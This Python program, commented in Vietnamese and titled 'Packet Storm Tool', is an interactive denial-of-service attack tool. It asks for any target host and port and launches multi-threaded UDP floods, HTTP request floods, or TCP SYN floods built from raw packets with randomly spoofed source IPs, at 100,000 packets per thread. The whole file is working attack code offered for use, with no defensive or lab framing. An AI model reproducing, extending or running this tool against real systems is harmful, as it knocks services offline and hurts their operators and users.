import socket
import threading
import time
import random
import struct
import os
from concurrent.futures import ThreadPoolExecutor

class HighPerformancePacketSender:
    def __init__(self):
        self.sent_packets = 0
        self.running = False
        self.start_time = 0
        
    def create_udp_packets(self):
        """Tạo các loại UDP packet khác nhau"""
        packets = []
        
        # Hex payloads
        hex_payloads = [
            bytes.fromhex("DEADBEEF" * 250),  # 1000 bytes
            bytes.fromhex("C0DECAFE" * 250),
            bytes.fromhex("FACEB00C" * 250),
            bytes.fromhex("BAADF00D" * 250),
            bytes.fromhex("CAFEBABE" * 250),
            bytes.fromhex("0D15EA5E" * 250),
            bytes.fromhex("DEADC0DE" * 250),
            bytes.fromhex("B16B00B5" * 250),
        ]
        
        # Random data packets
        for _ in range(10):
            size = random.randint(500, 1500)
            packets.append(os.urandom(size))
        
        # Pattern packets
        patterns = [b"A", b"B", b"X", b"\x00", b"\xFF", b"\x01"]
        for pattern in patterns:
            packets.append(pattern * 1000)
        
        # Add hex payloads
        packets.extend(hex_payloads)
        
        return packets

    def create_tcp_syn_packet(self, src_ip, dst_ip, src_port, dst_port):
        """Tạo TCP SYN packet"""
        # IP Header
        ip_ver = 4
        ip_ihl = 5
        ip_tos = 0
        ip_tot_len = 40
        ip_id = random.randint(1, 65535)
        ip_frag_off = 0
        ip_ttl = 255
        ip_proto = socket.IPPROTO_TCP
        ip_check = 0
        ip_saddr = socket.inet_aton(src_ip)
        ip_daddr = socket.inet_aton(dst_ip)
        
        ip_ihl_ver = (ip_ver << 4) + ip_ihl
        ip_header = struct.pack('!BBHHHBBH4s4s', 
                              ip_ihl_ver, ip_tos, ip_tot_len, ip_id,
                              ip_frag_off, ip_ttl, ip_proto, ip_check,
                              ip_saddr, ip_daddr)
        
        # TCP Header (SYN)
        tcp_source = src_port
        tcp_dest = dst_port
        tcp_seq = random.randint(0, 4294967295)
        tcp_ack_seq = 0
        tcp_doff = 5
        tcp_fin = 0
        tcp_syn = 1
        tcp_rst = 0
        tcp_psh = 0
        tcp_ack = 0
        tcp_urg = 0
        tcp_window = socket.htons(5840)
        tcp_check = 0
        tcp_urg_ptr = 0
        
        tcp_offset_res = (tcp_doff << 4)
        tcp_flags = tcp_fin + (tcp_syn << 1) + (tcp_rst << 2) + (tcp_psh << 3) + (tcp_ack << 4) + (tcp_urg << 5)
        
        tcp_header = struct.pack('!HHLLBBHHH', tcp_source, tcp_dest, tcp_seq,
                               tcp_ack_seq, tcp_offset_res, tcp_flags,
                               tcp_window, tcp_check, tcp_urg_ptr)
        
        return ip_header + tcp_header

    def udp_flood_worker(self, host, port, worker_id, packets_per_worker=100000):
        """Worker thread cho UDP flood"""
        local_sent = 0
        packets = self.create_udp_packets()
        
        print(f"[Thread {worker_id}] 🚀 Starting UDP flood...")
        
        while local_sent < packets_per_worker and self.running:
            try:
                # Tạo socket mới cho mỗi batch
                sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                sock.settimeout(0.5)
                
                # Gửi nhiều packet trong một lần
                for _ in range(100):  # Batch size
                    if local_sent >= packets_per_worker:
                        break
                    
                    packet = random.choice(packets)
                    sock.sendto(packet, (host, port))
                    local_sent += 1
                    self.sent_packets += 1
                
                sock.close()
                
            except Exception as e:
                # Continue on errors
                continue
        
        print(f"[Thread {worker_id}] ✅ Completed: {local_sent} packets")

    def tcp_syn_worker(self, host, port, worker_id, packets_per_worker=100000):
        """Worker thread cho TCP SYN flood"""
        local_sent = 0
        
        print(f"[Thread {worker_id}] 🚀 Starting TCP SYN flood...")
        
        try:
            # Thử dùng raw socket (cần quyền admin)
            sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_TCP)
        except:
            # Fallback to normal socket
            sock = None
        
        while local_sent < packets_per_worker and self.running:
            try:
                if sock:
                    # Raw socket SYN flood
                    src_ip = f"{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}"
                    src_port = random.randint(1024, 65535)
                    
                    syn_packet = self.create_tcp_syn_packet(src_ip, host, src_port, port)
                    sock.sendto(syn_packet, (host, 0))
                else:
                    # Normal socket connection attempt
                    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    s.settimeout(0.1)
                    s.connect_ex((host, port))
                    s.close()
                
                local_sent += 1
                self.sent_packets += 1
                
            except Exception as e:
                continue
        
        if sock:
            sock.close()
        
        print(f"[Thread {worker_id}] ✅ Completed: {local_sent} packets")

    def http_flood_worker(self, host, port, worker_id, packets_per_worker=100000):
        """Worker thread cho HTTP flood"""
        local_sent = 0
        
        print(f"[Thread {worker_id}] 🚀 Starting HTTP flood...")
        
        http_requests = [
            b"GET / HTTP/1.1\r\nHost: " + host.encode() + b"\r\n\r\n",
            b"POST / HTTP/1.1\r\nHost: " + host.encode() + b"\r\nContent-Length: 100\r\n\r\n" + b"A" * 100,
            b"HEAD / HTTP/1.1\r\nHost: " + host.encode() + b"\r\n\r\n",
        ]
        
        while local_sent < packets_per_worker and self.running:
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(2)
                sock.connect((host, port))
                
                # Gửi multiple requests
                for _ in range(10):
                    if local_sent >= packets_per_worker:
                        break
                    
                    request = random.choice(http_requests)
                    sock.send(request)
                    local_sent += 1
                    self.sent_packets += 1
                
                sock.close()
                
            except Exception as e:
                continue
        
        print(f"[Thread {worker_id}] ✅ Completed: {local_sent} packets")

    def start_attack(self, host, port, threads, method='udp', packets_per_thread=100000):
        """Bắt đầu tấn công"""
        self.sent_packets = 0
        self.running = True
        self.start_time = time.time()
        
        print(f"\n🎯 Starting {method.upper()} Attack")
        print(f"📍 Target: {host}:{port}")
        print(f"🧵 Threads: {threads}")
        print(f"📦 Packets per thread: {packets_per_thread:,}")
        print(f"⚡ Total packets: {threads * packets_per_thread:,}")
        print("=" * 50)
        
        # Chọn phương thức tấn công
        if method == 'udp':
            worker_func = self.udp_flood_worker
        elif method == 'tcp':
            worker_func = self.tcp_syn_worker
        elif method == 'http':
            worker_func = self.http_flood_worker
        else:
            print("❌ Unknown method. Using UDP.")
            worker_func = self.udp_flood_worker
        
        # Thread để hiển thị progress
        progress_thread = threading.Thread(target=self.show_progress, daemon=True)
        progress_thread.start()
        
        # Khởi chạy worker threads
        with ThreadPoolExecutor(max_workers=threads) as executor:
            futures = []
            for i in range(threads):
                future = executor.submit(worker_func, host, port, i, packets_per_thread)
                futures.append(future)
            
            # Chờ tất cả hoàn thành
            for future in futures:
                future.result()
        
        self.running = False
        self.show_final_stats()

    def show_progress(self):
        """Hiển thị progress real-time"""
        while self.running:
            elapsed = time.time() - self.start_time
            if elapsed > 0:
                pps = self.sent_packets / elapsed
                
                print(f"\r📊 Progress: {self.sent_packets:,} packets | "
                      f"Speed: {pps:,.0f} pps | "
                      f"Elapsed: {elapsed:.1f}s", end='', flush=True)
            
            time.sleep(0.5)

    def show_final_stats(self):
        """Hiển thị thống kê cuối"""
        total_time = time.time() - self.start_time
        
        print(f"\n\n{'='*50}")
        print("✅ ATTACK COMPLETED")
        print(f"{'='*50}")
        print(f"📦 Total Packets Sent: {self.sent_packets:,}")
        print(f"⏰ Total Time: {total_time:.2f} seconds")
        print(f"⚡ Average Speed: {self.sent_packets/total_time:,.0f} packets/second")
        print(f"📊 Packets per Second: {self.sent_packets/total_time:,.0f} pps")
        print(f"🎯 Target: {getattr(self, 'target_host', 'N/A')}:{getattr(self, 'target_port', 'N/A')}")
        print(f"{'='*50}")

    def display_banner(self):
        """Hiển thị banner"""
        os.system('cls' if os.name == 'nt' else 'clear')
        
        banner = """
╔══════════════════════════════════════════════════╗
║               🚀 PACKET STORM TOOL              ║
║           High-Performance Packet Sender         ║
╚══════════════════════════════════════════════════╝

⚡ Features:
├── UDP Flood (Hex Payloads)
├── TCP SYN Flood  
├── HTTP Request Flood
├── Multi-threaded (100k packets/thread)
└── Real-time Statistics

🎯 Usage:
• Each thread sends 100,000 packets
• Multiple attack methods
• High-speed performance
        """
        print(banner)

    def run(self):
        """Chạy tool"""
        self.display_banner()
        
        while True:
            try:
                print("\n🎯 Enter attack parameters:")
                host = input("📍 Target Host (IP/Domain): ").strip()
                
                # Resolve domain to IP
                try:
                    if not host.replace('.', '').isdigit():
                        ip = socket.gethostbyname(host)
                        print(f"🔍 Resolved to IP: {ip}")
                        host = ip
                except:
                    print("⚠️  Could not resolve domain, using as-is")
                
                port = int(input("🎯 Target Port: ").strip())
                threads = int(input("🧵 Number of Threads: ").strip())
                
                print("\n⚡ Attack Methods:")
                print("1. UDP Flood (Recommended)")
                print("2. TCP SYN Flood")
                print("3. HTTP Flood")
                
                method_choice = input("🎯 Select method (1-3, default 1): ").strip()
                methods = {'1': 'udp', '2': 'tcp', '3': 'http'}
                method = methods.get(method_choice, 'udp')
                
                packets_per_thread = 100000  # Mặc định 100k packet mỗi luồng
                
                print(f"\n⚠️  Ready to launch attack:")
                print(f"📍 Target: {host}:{port}")
                print(f"⚡ Method: {method.upper()}")
                print(f"🧵 Threads: {threads}")
                print(f"📦 Packets/Thread: {packets_per_thread:,}")
                print(f"💥 Total Packets: {threads * packets_per_thread:,}")
                
                confirm = input("\n🚀 Start attack? (y/N): ").lower()
                if confirm == 'y':
                    self.target_host = host
                    self.target_port = port
                    self.start_attack(host, port, threads, method, packets_per_thread)
                else:
                    print("❌ Attack cancelled.")
                
                # Hỏi có tiếp tục không
                again = input("\n🔄 Launch another attack? (y/N): ").lower()
                if again != 'y':
                    print("👋 Goodbye!")
                    break
                    
            except KeyboardInterrupt:
                print("\n\n🛑 Tool stopped by user")
                break
            except Exception as e:
                print(f"❌ Error: {e}")
                continue

if __name__ == "__main__":
    # Check for admin privileges for raw sockets
    if os.name != 'nt' and os.geteuid() != 0:
        print("⚠️  Warning: Raw socket features require root privileges")
        print("💡 Run with: sudo python packet_tool.py")
    
    tool = HighPerformancePacketSender()
    tool.run()
